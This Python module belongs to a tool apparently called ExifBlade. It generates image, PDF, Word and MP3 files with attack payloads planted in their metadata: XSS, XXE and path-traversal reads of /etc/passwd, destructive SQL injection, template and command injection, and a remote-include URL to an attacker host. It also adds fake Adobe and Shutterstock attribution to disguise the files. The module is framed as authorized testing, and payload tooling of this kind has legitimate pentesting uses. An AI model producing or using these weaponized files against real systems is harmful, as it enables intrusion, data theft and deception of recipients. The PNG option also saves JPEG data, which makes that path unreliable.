"""
ExifBlade - Generator Module
Generates test files with weaponized metadata for authorized security testing
"""

import os
import random
from pathlib import Path
from typing import Dict, List, Optional

from ..models import GenerationResult

PAYLOADS = {
    "xss":  '<script>alert(document.cookie)</script>',
    "xxe":  '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    "sqli": "' OR '1'='1'; DROP TABLE users--",
    "ssti": "{{7*7}}{{config}}${7*7}",
    "cmd":  "; id; whoami; cat /etc/passwd ;",
    "lfi":  "../../../../etc/passwd",
    "rfi":  "http://attacker.com/shell.php",
}

FAKE_META = {
    "author":   "Adobe Systems",
    "software": "Adobe Photoshop CC 2023",
    "comment":  "Stock photo from Shutterstock",
    "date":     "2023:01:15 10:30:00",
}


def build_payload_dict(payload_type: str, custom: Optional[str]) -> Dict[str, str]:
    if custom:
        return {"custom": custom}
    if payload_type == "all":
        return PAYLOADS
    return {payload_type: PAYLOADS.get(payload_type, "")}


def generate_jpg(out: str, payloads: Dict[str, str]) -> bool:
    import piexif
    from PIL import Image, ImageDraw

    img = Image.new("RGB", (800, 600), color=(200, 210, 220))
    draw = ImageDraw.Draw(img)
    for _ in range(5000):
        x, y = random.randint(0, 799), random.randint(0, 599)
        draw.point((x, y), fill=(random.randint(180, 240), random.randint(190, 230), random.randint(200, 240)))
    
    draw.rectangle([50, 50, 750, 550], outline=(150, 160, 170), width=2)
    
    exif_dict = {
        "0th": {
            piexif.ImageIFD.ImageDescription: list(payloads.values())[0].encode() if payloads else b"",
            piexif.ImageIFD.Make:             list(payloads.values())[-1].encode() if payloads else b"",
            piexif.ImageIFD.Model:            FAKE_META["software"].encode(),
            piexif.ImageIFD.Software:         FAKE_META["software"].encode(),
            piexif.ImageIFD.Artist:           FAKE_META["author"].encode(),
            piexif.ImageIFD.Copyright:        b"(c) 2023 Adobe Stock",
            piexif.ImageIFD.DateTime:         FAKE_META["date"].encode(),
        },
        "Exif": {
            piexif.ExifIFD.UserComment: b"ASCII\x00\x00\x00" + "; ".join(payloads.values()).encode(),
            piexif.ExifIFD.DateTimeOriginal:  FAKE_META["date"].encode(),
        },
        "GPS": {
            piexif.GPSIFD.GPSLatitudeRef:  b"N",
            piexif.GPSIFD.GPSLatitude:     [(37, 1), (25, 1), (1920, 100)],
            piexif.GPSIFD.GPSLongitudeRef: b"W",
            piexif.GPSIFD.GPSLongitude:    [(122, 1), (5, 1), (264, 100)],
        },
    }
    exif_bytes = piexif.dump(exif_dict)
    img.save(out, "JPEG", exif=exif_bytes, quality=85)
    return True


def generate_pdf(out: str, payloads: Dict[str, str]) -> bool:
    from PyPDF2 import PdfWriter
    writer = PdfWriter()
    writer.add_blank_page(width=612, height=792)
    payload_str = " | ".join(payloads.values())
    writer.add_metadata({
        "/Author":   list(payloads.values())[0] if payloads else "",
        "/Title":    FAKE_META["comment"],
        "/Subject":  list(payloads.values())[-1] if payloads else "",
        "/Creator":  FAKE_META["software"],
        "/Keywords": payload_str[:200],
    })
    with open(out, "wb") as f:
        writer.write(f)
    return True


def generate_docx(out: str, payloads: Dict[str, str]) -> bool:
    from docx import Document
    doc = Document()
    doc.add_heading("Weaponized Metadata Test", 0)
    props = doc.core_properties
    props.author = list(payloads.values())[0] if payloads else FAKE_META["author"]
    props.title = FAKE_META["comment"]
    props.subject = "; ".join(payloads.values())[:200]
    props.comments = list(payloads.values())[0] if payloads else ""
    doc.save(out)
    return True


def generate_mp3(out: str, payloads: Dict[str, str]) -> bool:
    from mutagen.id3 import ID3, TIT2, TPE1, TALB, TCOM, COMM, TXXX, ID3NoHeaderError
    with open(out, 'wb') as f:
        f.write(b'\xff\xfb\x90\x00' + b'\x00' * 413) # silent frame
    try:
        tags = ID3(out)
    except ID3NoHeaderError:
        tags = ID3()
    
    payload_str = list(payloads.values())[0] if payloads else ""
    tags.add(TIT2(encoding=3, text=payload_str))
    tags.add(TPE1(encoding=3, text=list(payloads.values())[-1] if payloads else FAKE_META["author"]))
    tags.add(TALB(encoding=3, text=FAKE_META["comment"]))
    tags.add(COMM(encoding=3, lang="eng", desc="Comment", text="; ".join(payloads.values())[:200]))
    for name, val in payloads.items():
        tags.add(TXXX(encoding=3, desc=f"Payload_{name}", text=val))
    tags.save(out)
    return True


GENERATORS = {
    "jpg": generate_jpg,
    "png": generate_jpg,
    "pdf": generate_pdf,
    "docx": generate_docx,
    "mp3": generate_mp3,
}


def generate_file(file_type: str, payload_type: str, out: Optional[str] = None, custom_payload: Optional[str] = None) -> GenerationResult:
    """Main entry point for generation."""
    payloads = build_payload_dict(payload_type, custom_payload)
    target_out = out or f"output_{payload_type}.{file_type}"
    
    os.makedirs(Path(target_out).parent, exist_ok=True)
    
    gen_func = GENERATORS.get(file_type)
    if not gen_func:
        return GenerationResult(False, target_out, file_type, payload_type, f"Unsupported type: {file_type}")
    
    try:
        success = gen_func(target_out, payloads)
        if success:
            return GenerationResult(True, target_out, file_type, payload_type)
        else:
            return GenerationResult(False, target_out, file_type, payload_type, "Unknown error during generation.")
    except Exception as e:
        return GenerationResult(False, target_out, file_type, payload_type, str(e))
